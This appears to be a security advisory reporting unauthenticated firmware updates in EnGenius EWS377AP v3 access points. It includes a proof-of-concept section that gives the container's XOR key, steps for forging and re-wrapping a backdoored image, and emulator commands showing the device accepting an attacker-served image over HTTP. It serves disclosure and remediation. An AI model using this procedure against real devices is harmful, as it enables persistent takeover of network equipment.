# EnGenius EWS377AP v3 — Firmware update without authenticity check: managed/cloud firmware is fetched over plain HTTP (MD5 from the same channel) and accepted by the updater after keyless checks only

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-345: Insufficient Verification of Data Authenticity (primary); CWE-494: Download of Code Without Integrity Check; CWE-319: Cleartext Transmission of Sensitive Information |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` (`8.1` with `UI:N` if controller/cloud auto-pushes updates; `7.1`/`7.5` with `AV:A` for LAN-only ARP spoofing) |
| Affected firmware | EWS377APv3-v3.9.3.2_c1.9.51.bin (v3.9.3.2, CAPWAP c1.9.51, Qualcomm IPQ807x, OpenWrt derived) |
| SHA-256 | 046f21f9486bd28598934c4a8bd7bfb2db07e9f29d7a89a50e3d7d1aea1087af |
| Vendor | EnGenius |
| Firmware ID | B07-16 |
| Report date | 2026-12-29 |

## Summary

The EWS377AP v3 access point installs firmware updates without any cryptographic authenticity check.
The update container carries a plain MD5, the FIT images inside it only CRC32 values, and the device-side
updater (`/sbin/sysupgrade`, `bin/header`, `usr/bin/dumpimage`, `lib/upgrade/platform.sh`) checks nothing but
these keyless values and the container header fields. In the managed/cloud update flow the device fetches the
firmware list — including the `md5sum` it is supposed to compare against — and the firmware image itself over
plain HTTP (`sbin/getLatestFWInfo.sh`, `sbin/doDownloadFW.sh`; the EnGenius Cloud agent `app_agentd` uses
`wget http://…` as well). When a firmware check/upgrade is triggered by an administrator, controller or cloud platform, an attacker who can
intercept and answer these plain-HTTP requests (on the upstream routed path between the AP and the remote firmware
server/cloud — `AV:N/AC:H` — or on the local LAN via ARP/DNS spoofing — `AV:A/AC:H`) can serve an arbitrary image
together with its own MD5 without possessing any device credentials; the device passes the MD5 gate, accepts the
image through its validation path, and proceeds to the `ubiformat` NAND flash step (`UI:R` is used in the primary
vector because unprompted periodic polling without an operator/controller trigger was not confirmed). In QEMU
emulation, the vendor user space downloaded an attacker-built image with the unmodified vendor scripts over HTTP,
the MD5 gate matched and `/sbin/sysupgrade --test` (the complete vendor validation path prior to NAND flashing)
accepted it (exit 0), while a damaged copy was rejected.

## Vulnerability Details

**1. The container is protected by nothing keyed** (`poc/senaofw.py decode`). Layout = public Senao format of
OpenWrt `firmware-utils/src/mksenaofw.c`: 0x04/0x08 vendor_id/product_id `0x0101`/`0x011a`; 0x0c version `3.9.3.2`;
0x1c firmware_type 0 (combo, followed by a 40-byte capwap header + model `EWS377APv3` at 0x88); 0x20 filesize
28,185,216; **0x28 MD5 of the decoded payload** `29def873f817012ca2bc0406a3f51440`; 0x58 byte-sum 0x3ed (**not
verified** by the device decoder, see Emulation, Level 2); 0x5c "magic key" 0x12345678 — the XOR keystream is derived
from this constant, payload byte *i* is XORed with `(0x12345678 >> (i % 8)) & 0xff` = `78 3c 9e cf 67 b3 59 ac`;
0x92 payload = U-Boot FIT (28,185,216 bytes) XOR keystream. Anyone can decode, modify and re-wrap an image.

**2. The FIT contains only CRC32 values.** `/images/script` (flash.scr, 1,997 B, `3a2bacd1`), `/images/ubi-dcf446f4…`
(openwrt-ipq-ipq807x-ubi-root.img, 25,559,040 B, `ec996396`) and `/images/wififw_ubi_v2-876b7d70…` (2,621,440 B,
`18bc0bce`); every image node has exactly `hash@1 { algo = "crc32"; value = <crc32> }` — no `signature` node, no key,
no `signed` configuration. The vendor release itself is unsigned.

**3. Device-side "verification" is MD5 plus structure** (`rootfs/` = SquashFS `ubi_rootfs` of the image):

- `sbin/sysupgrade:124-133` — a container is decoded in place by `header -x`; the exit status is not checked.
  `bin/header` only runs `md5sum` on the decoded data ("MD5 check OK!" at 0x1f2a, "Checksum check failed!" at 0x2496)
  and **deletes the image file** on a mismatch.
- `lib/upgrade/platform.sh:361-422` `platform_check_image()` — `dumpimage -l` (is it a FIT), a section named `ubi`
  must exist, `image_demux` (`dumpimage -i … -o /tmp/<section>.bin`, no hash check), `dumpimage -c`. Nothing looks at
  a signature: `grep -E "usign|signify|ucert|openssl|signature"` over `sbin/sysupgrade` and `lib/upgrade/*.sh` has no
  hit (`usign`/`signify` are used by `opkg-key` only).
- `lib/upgrade/check_senao_image_header.sh:8-15` — returns 0 for vendor/product id `0101`/`011a` **or for any image
  whose magic is `27051956`/`d00dfeed`**, i.e. for every decoded FIT.
- The bytes extracted by `image_demux` are what gets written: `lib/upgrade/nand.sh:222` `ubiformat "${mtddev}" -y -f "${ubi_file}"`.

![image](image/3.png)

**4. Firmware list and image travel over plain HTTP, the digest over the same channel.**
`rootfs/sbin/getLatestFWInfo.sh:36` fetches `http://$fw_url/ews/lastfwlist?device[0][type]=ap&device[0][sku]=…&device[0][model]=…`
with curl (no TLS), parses the JSON and stores the server-supplied `md5sum` in `/tmp/newfwmd5sum` (line 73).
`rootfs/sbin/doDownloadFW.sh:14-15` fetches `http://$fw_url/ews/download.php?p=$id` into `/tmp/firmware.img`.
They are run from the management-API library `lib/libsnjson.so` (exported handlers include `json_post_mgm_fw_check`,
`json_post_mgm_fw_download`, `json_get_mgm_fw_download`, `json_mgm_fw_upgrade`); its command templates are
`sh /sbin/getLatestFWInfo.sh %s &` (0x62ac4), `sh /sbin/doDownloadFW.sh %d %s &` (0x62c14),
`cat /tmp/newfwmd5sum| tr -d '\n'` (0x62c38) versus `md5sum /tmp/firmware.img |awk '{print $1}' | tr -d '\n'`
(0x62c58, mismatch → `API_FILE_MD5SUM_ERROR`) and `(sleep 3; killall …; /sbin/sysupgrade /tmp/firmware.img) &`
(0x71b30). `usr/sbin/app_agentd` (EnGenius Cloud agent, methods `UpgradeFW`/`DoManualFirmwareUpgrade`/`GetFwUpgradeURL`)
downloads with `wget --no-check-certificate -O/tmp/firmware.img http://%s:%d/%s &` (0x2c6dd).

![image](image/1.png)
![image](image/2.png)

**5. All other entry points end in the same unchecked updater.** Web upload (`www/cgi-bin/upload.cgi` → `/tmp/firmware.img` →
LuCI `easyflashops.lua`: `senao_image_header_check` → `/sbin/sysupgrade %s %q`), the OpenAPI on port 4430 (`json_mgm_localupgradeimage`,
`json_fw_upgrade`), the CLI (`fwupgrade`, arbitrary URL) and the U-Boot recovery path, where the image ships its own flash script
(`imxtract` / `nand erase 0x01000000 0x06f00000` / `nand write $fileaddr 0x01000000 0x01860000`, no verification command).

## Proof of Concept

Scripts are in `poc/`; values below are from the recorded run (`emulation_evidence/poc_fullsystem/`, `…/poc_level2/`).

1. **Unpack** (Python stdlib + ubireader + unsquashfs): `python3 poc/senaofw.py decode EWS377APv3-v3.9.3.2_c1.9.51.bin payload.bin`
   → header MD5 = MD5 of the decoded payload; `python3 poc/senaofw.py fit payload.bin` → three images, crc32 only.
2. **Build an attacker image** — `poc/forge_unsigned_fw.py`: copy the rootfs, append two lines to `/etc/rc.local` (an
   `echo … > /dev/console` marker standing in for a backdoor), rebuild the SquashFS (xz, ARM BCJ, 256 KiB blocks), pad it
   with 0xFF to the original volume size and splice it LEB by LEB into the original UBI image (EC/VID headers, volume table,
   kernel and `rootfs_data` volumes untouched), put the UBI image back into the FIT and update its `hash@1` crc32
   (`ec996396` → `1150e44c`), re-wrap with the vendor header (same ids/version/model, new plain MD5). Result:
   `EWS377APv3-PoC-unsigned.bin`, 28,185,362 bytes, sha256 `90a8386f43fb6f1bcfd9783eafed017d34d34912a3aa085e9f5003a63f03b2d9`,
   header MD5 `782b1f51baba0c395ab1148300d105de`; 18,788,216 of 28,185,362 bytes differ from the vendor image (66.7 %).
   Rebuilding with the script is bit-reproducible (sha256 `1d4c6282afd7ad98a33eaaad160621fbc6f1d86025d7763025618c8f0f3594fb`) and gives the
   same rootfs content, modes and sizes; the recorded image differs only in file timestamps (a fix pinning the mtime of the modified file
   came after the run). `poc/poc_verify.py` carves `ubi_rootfs` back out of an image and shows the injected `/etc/rc.local`;
   `poc/level2_header_check.sh` runs the firmware's own `bin/header` and `usr/bin/dumpimage` under `qemu-arm`.

![image](image/4_emulation.png)

3. **Managed-update flow against an attacker-controlled server** (`poc/emu/guest_poc.sh`, run inside the emulated
   device after its normal boot; vendor scripts unmodified):
   ```sh
   sh /sbin/getLatestFWInfo.sh 10.0.2.2:<port>     # list + md5sum from the attacker (HTTP)
   sh /sbin/doDownloadFW.sh 7331 10.0.2.2:<port>   # attacker-built image -> /tmp/firmware.img (HTTP)
   a=$(cat /tmp/newfwmd5sum | tr -d '\n'); b=$(md5sum /tmp/firmware.img | awk '{print $1}' | tr -d '\n')   # vendor gate
   sh -x /sbin/sysupgrade --test /tmp/firmware.img   # vendor validation path, no flashing
   ```
   Observed: MD5 gate `13a894e2517735a3e9c623313777211b` = `13a894e2517735a3e9c623313777211b` (MATCH);
   `header -x`: "MD5 check OK! / header: Return OK"; `dumpimage -i` extracted the three sections; `dumpimage -c` ran;
   **`sysupgrade --test` exit status 0**. The extracted `/tmp/ubi-dcf446f4….bin` has md5 `f1c8f5fea072f761ecce8ff109c5fb28`,
   identical to the attacker-built UBI image on the host — these are the bytes `ubiformat` writes. In the real flow the
   vendor library then runs `/sbin/sysupgrade /tmp/firmware.img` (without `--test`): same checks, then flashing.
4. **Controls**: a copy of the attacker image with one flipped byte and a stale MD5 fails the gate (`45e4c049…` ≠
   `13a894e2…`), `header -x` deletes it and `sysupgrade --test` exits 1 ("Image check 'platform_check_image' failed."); the genuine image exits 0.

## Emulation Verification

**Level 2 — qemu-user (`qemu-arm -L rootfs`, bubblewrap jail), `poc/level2_header_check.sh`.** Vendor
`bin/header -x`: genuine image → "MD5 check OK! / header: Return OK" (exit 0); attacker-built image → identical
output, exit 0, first bytes now `d0 0d fe ed`; damaged copy → "Checksum check failed!", exit 255, file deleted.
Altering single header fields of the genuine image shows what the decoder checks: byte-sum `0xdeadbeef`, magic
`0x87654321`, vendor id `0x0202`, filesize −1 → still "Return OK"; only the MD5 field matters (the XOR key is the fixed
default, not the header value). Vendor `usr/bin/dumpimage -l` lists the attacker image with its recomputed hash `1150e44c`.

**Level 1 — full-system QEMU 10.2.1, `qemu-system-arm -M virt -cpu cortex-a15 -m 768 -smp 2`, TCG.** The vendor
user space (ARM32/musl, procd) runs as initramfs on a Debian `vmlinuz-6.1.0-50-armmp` kernel — the vendor 4.4.60
kernel produces no console on `virt` (Qualcomm IPQ807x serial, `emulation_evidence/README_run.md`). Boot recipe and
first boot evidence come from the Codex pass (`emulation_evidence/`: vendor `/init` → procd → rc sequence,
`procd: - init complete -`, lighttpd on 80/443, senao-openapi-server on 4430/8000, app_agentd on 9090, LuCI login page
reporting EWS377APv3 / 3.9.3.2). The PoC driver keeps QEMU and the fake firmware server in a loopback-only network
namespace, so the vendor daemons cannot reach the real network:
```
bash poc/emu/run_poc.sh <out> <work> <ubi_rootfs.sqsh> <vendor.bin> <PoC.bin> <damaged.bin>
#   = unshare -Urn sh -c 'ip link set lo up; python3 -I poc/emu/run_vm_poc.py --lab poc/emu --work <work> --rootfs <work>/rootfs --image <sqsh> --out <out> ...'
```
- vendor rc sequence finished after 285 s (uptime 295.07 s), the device's own web UI answered `200`; the attacker server
  received the device's plain-HTTP requests — `GET /ews/lastfwlist?device[0][type]=ap&device[0][sku]=TW&device[0][model]=EWS377APv3`,
  `GET /ews/download.php?p=7331|7332|7330`, `User-Agent: curl/7.61.1`, no TLS — and answered with its own list and images (`cloud.log`);
- guest transcript (`poc.log`): attacker-built image — MD5 gate MATCH, `sysupgrade --test` exit **0**; damaged copy — MD5
  gate MISMATCH, exit **1**; genuine image — exit **0**; the md5 of the UBI image the device extracted equals the host-side
  md5 of the attacker-built UBI image (`f1c8f5fe…`) resp. the vendor one (`72579430…`);
- afterwards the web UI still answered `HTTP/1.1 200 OK`; QEMU was stopped by the driver, no `qemu-system` process of this report remains.

![image](image/5_emulation.png)

| Claim (static) | Dynamic result |
|---|---|
| List and image are fetched over plain HTTP from `fw_url` | captured as plain `GET` requests with `curl` user agent on the fake server |
| MD5 comes from the same channel and is the only download gate | attacker list md5 = attacker image md5 → MATCH; flipped byte → MISMATCH |
| `bin/header` checks MD5 only, key is fixed | genuine and attacker image "Return OK"; single-field probes: only the MD5 matters |
| `platform_check_image` has no authenticity check | attacker image (66.7 % of bytes changed) → `sysupgrade --test` exit 0 |
| Bytes that would be flashed are the attacker's | md5 of the `dumpimage -i` output in the guest == md5 of the forged UBI image |

Not verified: the NAND write itself and the reboot into `sysupgrade nand` (the VM has no NAND/UBI devices; `--test` stops
before `ubus call system nandupgrade`); the boot of the attacker image on real hardware (the forged SquashFS was built with
stock squashfs-tools 4.7.5, so its compressor-options block differs from the vendor's OpenWrt build — an attacker would use
the vendor SDK toolchain); the HTTPS management API call that passes `fw_url` (the vendor scripts were invoked with the same
arguments instead). Emulation artefacts: the vendor helper `setconfig -g 4` segfaults in the VM, so `getLatestFWInfo.sh` takes its
default branch and sends `sku=TW`; `/tmp/sysinfo/model` is the VM's `linux,dummy-virt`; daemons unrelated to the update path crash-loop under TCG.

## Impact

An on-path attacker against the managed/cloud update traffic — or anyone who can impersonate the firmware server or
the management controller — installs arbitrary firmware on every reachable EWS377AP v3: persistent root-level code
execution on the AP, interception and manipulation of all traffic passing through it, a beachhead into the management
and the managed network, credential/PSK disclosure, and bricking (C/I/A high). The same missing verification lets an
authenticated administrator (or anyone who obtains the web/OpenAPI credentials) flash any image, and there is no
effective downgrade protection (only major 3 / minor < 7 is refused, `lib/upgrade/platform.sh:350`; `dumpimage` prints
"Version check is not enabled, upgrade to continue !!!").

## Suggested Remediation

1. Sign the update container (e.g. Ed25519 or RSA-PSS over the container hash) and verify the signature in
   `/sbin/sysupgrade` **and** in U-Boot before anything is written, with the public key in a read-only/fuse-protected
   location; refuse unsigned images unless an explicit development mode requiring physical action is enabled.
2. Serve `lastfwlist`, `download.php` and the cloud/agent downloads over TLS with certificate validation (or pin the
   vendor CA); never take the integrity value for an image from the same unprotected channel.
3. Remove the unchecked `header -x` path and the `--force` bypass from production builds, add real anti-rollback based
   on a monotonic counter, and stop shipping private keys (`/etc/agent.pem`, `lighttpd.pem`) in the image.

## Verification notes

Re-verified against the real file (sha256 `046f21f9…`) by unpacking it again (`poc/senaofw.py`, ubireader, unsquashfs)
and re-reading every cited script. Differences from the original analysis report (`state/batch_07_reports/B07-16/report.md`):
(1) the XOR key is not a guess from padding — it is `(0x12345678 >> (i % 8)) & 0xff` = `78 3c 9e cf 67 b3 59 ac`, derived
from the constant stored at 0x5c and public in OpenWrt `mksenaofw.c`; the report's "candidate key `a65387c3…`" is that key
XORed with the 0xFF padding. (2) The model string is at 0x88, not 0x87. (3) The anti-downgrade line
`[ $senao_version_major -eq 3 -a $senao_version_minor -lt 7 ] && return 1` is at `lib/upgrade/platform.sh:350`, not in
`check_senao_image_header.sh:14` (that file has 15 lines). (4) The header byte-sum at 0x58 is not verified by the device
decoder (shown dynamically), and the decoder deletes the image on an MD5 mismatch. (5) `check_senao_image_header.sh`
also passes for any FIT magic, so it is not an ID whitelist in practice. (6) The `app_agentd` plain-HTTP `wget` download is an
addition. Line numbers cited by the report (`getLatestFWInfo.sh:36/73`, `doDownloadFW.sh:14-15`, `sysupgrade:127-128/208`,
`platform.sh:361`, the three FIT images) were confirmed. The queue entry names the finding `OTHER_AUTH` under verdict `NO_VERIFY`;
it is reported as a vulnerability because the missing authenticity check is reachable from the network path without credentials.

## References

- Firmware URL: https://www.engeniustech.com/wp_firmware/EWS377APv3-v3.9.3.2_c1.9.51.bin
- Container format: https://github.com/openwrt/firmware-utils/blob/ee373272424c782fb2526ee94dd97a72b9c3ab38/src/mksenaofw.c
- Original analysis: `state/batch_07_reports/B07-16/report.md`, `verdict.json`; emulation evidence: `emulation_evidence/`
- Firmware ID: B07-16
